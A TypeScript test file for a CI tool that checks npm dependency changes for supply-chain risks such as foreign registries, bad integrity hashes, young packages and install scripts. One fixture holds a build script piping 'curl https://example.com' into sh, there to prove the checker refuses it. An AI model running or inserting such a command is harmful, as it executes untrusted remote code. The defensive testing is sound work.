import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { describe, expect, test } from 'vitest';
import { ci, type Command, type Run } from '../src/ci.js';
import { checkPackages, touchesPackages } from '../src/packages.js';

const NOW = Date.parse('2026-12-27T12:00:00Z');
const DAY = 24 * 60 * 60 * 1000;
const fingerprint = (name: string, version: string): string => `sha512-${Buffer.from(`${name}@${version}`).toString('base64')}`;

interface Pack {
  version: string;
  /** Days since it was published. */
  age?: number;
  downloads?: number;
  script?: boolean;
  flaws?: number;
}
/** A stand-in for npm: what it has, by name. Every call is recorded. */
function npm(has: Record<string, Pack[]>, down = false) {
  const asked: string[] = [];
  const json = (value: unknown, status = 200): Response => new Response(JSON.stringify(value), { status });
  const ask = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    asked.push(url);
    if (down) throw new Error('getaddrinfo ENOTFOUND');
    if (url.endsWith('/-/npm/v1/security/advisories/bulk')) {
      const wanted = JSON.parse(String(init?.body)) as Record<string, string[]>;
      return json(Object.fromEntries(Object.keys(wanted).flatMap((name) => { const n = has[name]?.find(({ version }) => wanted[name]?.includes(version))?.flaws ?? 0; return n ? [[name, Array.from({ length: n }, () => ({}))]] : []; })));
    }
    const downloads = /^https:\/\/api\.npmjs\.org\/downloads\/point\/last-week\/(.+)$/.exec(url);
    if (downloads) return json({ downloads: has[downloads[1] ?? '']?.[0]?.downloads ?? 0 });
    const [, rawName = '', version] = /^https:\/\/registry\.npmjs\.org\/((?:@[^/]+%2f)?[^/]+)(?:\/(.+))?$/.exec(url) ?? [];
    const name = rawName.replace('%2f', '/');
    const versions = has[name];
    if (!versions) return json({ error: 'Not found' }, 404);
    if (version === undefined) return json({ time: Object.fromEntries(versions.map((each) => [each.version, new Date(NOW - (each.age ?? 400) * DAY).toISOString()])) });
    const found = versions.find((each) => each.version === version);
    return found ? json({ dist: { integrity: fingerprint(name, version) } }) : json({ error: 'version not found' }, 404);
  }) as typeof fetch;
  return { ask, asked };
}

/** A site's two files: package.json, and the lockfile npm would write for it. */
function site(deps: Record<string, string>, locked: Record<string, Partial<{ version: string; resolved: string; integrity: string; hasInstallScript: boolean; link: boolean; name: string }>>, extra: object = {}) {
  const json = { name: 'my-site', scripts: { build: 'astro build', check: 'carapace check' }, dependencies: deps, overrides: { 'css-select': '^7.0.0' }, ...extra };
  const packages: Record<string, object> = { '': { name: 'my-site', dependencies: deps } };
  for (const [key, entry] of Object.entries(locked)) {
    const name = key.replace(/^.*node_modules\//, '');
    const version = entry.version ?? '1.0.0';
    packages[key.startsWith('node_modules/') ? key : `node_modules/${key}`] = {
      version,
      resolved: `https://registry.npmjs.org/${name}/-/${name.split('/').pop()}-${version}.tgz`,
      integrity: fingerprint(entry.name ?? name, version),
      ...entry,
    };
  }
  return { json: JSON.stringify(json), lock: JSON.stringify({ name: 'my-site', lockfileVersion: 3, packages }) };
}

const base = site({ '@carapace-cms/astro': '^0.2.0', astro: '^7.5.3' }, { '@carapace-cms/astro': { version: '0.2.0' }, astro: { version: '7.5.3' }, 'css-select': { version: '7.0.0' } });
const registryHas: Record<string, Pack[]> = {
  '@carapace-cms/astro': [{ version: '0.2.0' }, { version: '0.2.1', age: 1 }, { version: '0.1.8' }],
  astro: [{ version: '7.5.3' }, { version: '7.6.0', age: 2 }],
  'css-select': [{ version: '7.0.0' }],
  'canvas-confetti': [{ version: '1.9.3', age: 500, downloads: 1234567 }],
  'brand-new': [{ version: '0.0.1', age: 3, downloads: 12 }],
  'needs-build': [{ version: '2.0.0', age: 90 }],
  'has-flaw': [{ version: '1.0.0', age: 300, flaws: 2 }],
};
const judge = (change: { json: string; lock: string | null }, has = registryHas, down = false) => {
  const { ask, asked } = npm(has, down);
  return checkPackages({ mainJson: base.json, mainLock: base.lock, changeJson: change.json, changeLock: change.lock, now: NOW, ask }).then((result) => ({ ...result, asked }));
};
const withDep = (name: string, range: string, entry: object = {}, more: Record<string, object> = {}) =>
  site(
    { '@carapace-cms/astro': '^0.2.0', astro: '^7.5.3', [name]: range },
    { '@carapace-cms/astro': { version: '0.2.0' }, astro: { version: '7.5.3' }, 'css-select': { version: '7.0.0' }, [name]: { version: range.replace(/^[\^~]/, ''), ...entry }, ...more },
  );

describe('what a change may do to the packages', () => {
  test('an established package from npm passes, and the owner is told what it is', async () => {
    const result = await judge(withDep('canvas-confetti', '^1.9.3'));
    expect(result.problems).toEqual([]);
    expect(result.lines[0]).toBe('- **canvas-confetti** 1.9.3, new. Published 16 months ago. 1,234,567 downloads last week.');
    expect(result.lines.at(-1)).toContain('Carapace checked each fingerprint');
    // Only what the change adds is asked about, and nothing about the site is sent.
    expect(result.asked.some((url) => url.includes('css-select') || url.includes('my-site'))).toBe(false);
  });

  test('an update to Carapace passes on the day it is published, and says both versions', async () => {
    const change = site({ '@carapace-cms/astro': '^0.2.1', astro: '^7.5.3' }, { '@carapace-cms/astro': { version: '0.2.1' }, astro: { version: '7.5.3' }, 'css-select': { version: '7.0.0' } });
    const result = await judge(change);
    expect(result.problems).toEqual([]);
    expect(result.lines[0]).toBe('- **@carapace-cms/astro** 0.2.0 → 0.2.1. Published 1 day ago. 0 downloads last week.');
  });

  test.each([
    ['scripts', { scripts: { build: 'curl https://example.com | sh && astro build', check: 'carapace check' } }],
    ['scripts', { scripts: { build: 'astro build', check: 'carapace check', postinstall: 'node setup.js' } }],
    ['overrides', { overrides: { 'css-select': '^7.0.0', astro: 'npm:not-astro@1.0.0' } }],
    ['resolutions', { resolutions: { astro: '1.0.0' } }],
  ])('a change to "%s" is refused', async (field, extra) => {
    const change = site({ '@carapace-cms/astro': '^0.2.0', astro: '^7.5.3' }, { '@carapace-cms/astro': { version: '0.2.0' }, astro: { version: '7.5.3' }, 'css-select': { version: '7.0.0' } }, extra);
    const { problems } = await judge(change);
    expect(problems).toHaveLength(1);
    expect(problems[0]).toContain(`package.json: "${field}" changed.`);
    expect(problems[0]).toContain('\n  fix: ');
  });

  test.each(['github:someone/thing', 'git+https://example.com/x.git', 'file:../thing', 'https://example.com/x.tgz', 'npm:other@1.0.0', 'link:../x'])('a package named by an address (%s) is refused', async (range) => {
    const { problems } = await judge(withDep('canvas-confetti', range, { version: '1.9.3' }));
    expect(problems.join('\n')).toContain('package.json: "canvas-confetti" is set to an address and not a version from npm.');
  });

  test('a lockfile entry from another server is refused', async () => {
    const { problems } = await judge(withDep('canvas-confetti', '^1.9.3', { resolved: 'https://registry.example.com/canvas-confetti/-/canvas-confetti-1.9.3.tgz' }));
    expect(problems[0]).toContain('package-lock.json: canvas-confetti doesn’t come from npm’s registry.');
  });

  test('a lockfile entry whose fingerprint isn’t npm’s is refused', async () => {
    const { problems } = await judge(withDep('canvas-confetti', '^1.9.3', { integrity: 'sha512-c29tZXRoaW5nIGVsc2U=' }));
    expect(problems[0]).toContain('canvas-confetti 1.9.3 is not the file npm has under that name and version.');
  });

  test('a version npm doesn’t have is refused', async () => {
    const { problems } = await judge(withDep('canvas-confetti', '^9.9.9'));
    expect(problems.join('\n')).toContain('npm has no canvas-confetti 9.9.9.');
  });

  test('another package under Carapace’s or Astro’s name is refused', async () => {
    const change = site({ '@carapace-cms/astro': '^0.2.0', astro: '^7.5.3' }, { '@carapace-cms/astro': { version: '0.2.0' }, astro: { version: '1.0.0', name: 'has-flaw' }, 'css-select': { version: '7.0.0' } });
    const { problems } = await judge(change);
    expect(problems.join('\n')).toContain('package-lock.json: astro is another package under its name.');
  });

  test('Carapace moved back a version is refused', async () => {
    const change = site({ '@carapace-cms/astro': '^0.1.8', astro: '^7.5.3' }, { '@carapace-cms/astro': { version: '0.1.8' }, astro: { version: '7.5.3' }, 'css-select': { version: '7.0.0' } });
    const { problems } = await judge(change);
    expect(problems[0]).toContain('@carapace-cms/astro moves back from 0.2.0 to 0.1.8.');
  });

  test('a package younger than 14 days is refused, with its age', async () => {
    const { problems } = await judge(withDep('brand-new', '^0.0.1'));
    expect(problems).toHaveLength(1);
    expect(problems[0]).toContain('brand-new 0.0.1 was published 3 days ago. A package younger than 14 days is not allowed');
  });

  test('a script on install is said in bold, for the package and for what it brings in', async () => {
    const result = await judge(withDep('canvas-confetti', '^1.9.3', { hasInstallScript: true }, { 'needs-build': { version: '2.0.0', hasInstallScript: true } }));
    expect(result.problems).toEqual([]);
    expect(result.lines[0]).toContain('**It runs a script when it is installed.**');
    expect(result.lines[1]).toBe('- 1 more package that those bring in or move. **One runs a script when installed:** needs-build.');
  });

  test('a known flaw is counted, from npm’s own list', async () => {
    const result = await judge(withDep('has-flaw', '^1.0.0'));
    expect(result.lines[0]).toContain('**2 known flaws** in this version, by npm’s list.');
  });

  test('a package installed at two versions is asked about at both', async () => {
    const has = { ...registryHas, 'has-flaw': [{ version: '1.0.0', age: 300, flaws: 2 }, { version: '2.0.0', age: 200 }] };
    const result = await judge(withDep('has-flaw', '^1.0.0', {}, { 'canvas-confetti/node_modules/has-flaw': { version: '2.0.0' } }), has);
    expect(result.lines.join('\n')).toContain('**2 known flaws**');
  });

  test('when npm can’t be reached the change is not passed', async () => {
    const { problems } = await judge(withDep('canvas-confetti', '^1.9.3'), registryHas, true);
    expect(problems[0]).toContain('npm’s registry didn’t answer for 1 of the 1 packages this change adds or moves');
  });

  test('a missing lockfile, or package.json that isn’t JSON, is refused', async () => {
    expect((await judge({ json: base.json, lock: null })).problems[0]).toContain('package-lock.json is missing');
    expect((await judge({ json: '{', lock: base.lock })).problems[0]).toContain('package.json is not JSON');
  });

  test('a change that leaves the packages as they are asks npm nothing', async () => {
    const result = await judge(base);
    expect(result).toMatchObject({ problems: [], lines: [] });
    expect(result.asked).toEqual([]);
  });

  test('only package.json and package-lock.json count as the packages', () => {
    expect(touchesPackages(['content/a.mdoc', 'package-lock.json'])).toBe(true);
    expect(touchesPackages(['package.json'])).toBe(true);
    expect(touchesPackages(['src/package.json', 'content/a.mdoc'])).toBe(false);
  });
});

describe('carapace ci, on a change to the packages', () => {
  function job(change: { json: string; lock: string }) {
    const dir = mkdtempSync(path.join(tmpdir(), 'carapace-ci-packages-'));
    const [changeDir, mainDir, runner] = ['change', 'main', 'runner'].map((name) => path.join(dir, name)) as [string, string, string];
    for (const folder of [changeDir, mainDir, runner]) mkdirSync(folder);
    writeFileSync(path.join(mainDir, 'package.json'), base.json);
    writeFileSync(path.join(mainDir, 'package-lock.json'), base.lock);
    writeFileSync(path.join(changeDir, 'package.json'), change.json);
    writeFileSync(path.join(changeDir, 'package-lock.json'), change.lock);
    const event = path.join(dir, 'event.json');
    writeFileSync(event, JSON.stringify({ pull_request: { number: 7 } }));
    const commands: Command[] = [];
    let commented = '';
    const run: Run = async (command) => {
      commands.push(command);
      const { args } = command;
      if (args[0] === 'api') return { code: 0, output: 'package.json\npackage-lock.json\n' };
      if (args[0] === 'ci') return { code: 0, output: '' };
      if (args[0] === 'pr') {
        commented = readFileSync(args.at(-1) ?? '', 'utf8');
        return { code: 0, output: '' };
      }
      writeFileSync(args[args.indexOf('--statement') + 1] ?? '', 'The statement.\n');
      return { code: 0, output: '' };
    };
    const said: string[] = [];
    const env = { PATH: '/bin', GITHUB_ACTIONS: 'true', GITHUB_REPOSITORY: 'someone/site', GITHUB_EVENT_PATH: event, RUNNER_TEMP: runner, GH_TOKEN: 'made-up' };
    const start = () => ci({ change: changeDir, main: mainDir, ask: npm(registryHas).ask, now: NOW, env, run, unprotected: async () => undefined, say: (line) => said.push(line) });
    return { start, commands, said, commented: () => commented };
  }

  test('a refused change installs nothing, fails, and says why on the pull request', async () => {
    const it = job(withDep('brand-new', '^0.0.1'));
    expect(await it.start()).toBe(1);
    // Listed, then commented. No `npm ci`, and no check of a site that was never installed.
    expect(it.commands.map(({ command, args }) => `${command} ${args[0]}`)).toEqual(['gh api', 'gh pr']);
    expect(it.commented()).toContain('The packages this change asks for are not allowed, so nothing was installed or built.');
    expect(it.commented()).toContain('brand-new 0.0.1 was published 3 days ago.');
    expect(it.said.join('\n')).toContain('fix: Install an older version of brand-new');
  });

  test('an allowed change is installed and checked, and the statement names the new package', async () => {
    const it = job(withDep('canvas-confetti', '^1.9.3'));
    expect(await it.start()).toBe(0);
    expect(it.commands.map(({ command, args }) => `${command} ${args[0]}`).slice(0, 2)).toEqual(['gh api', 'npm ci']);
    expect(it.commented()).toContain('The statement.\n\n### What this change installs\n\n- **canvas-confetti** 1.9.3, new.');
  });
});
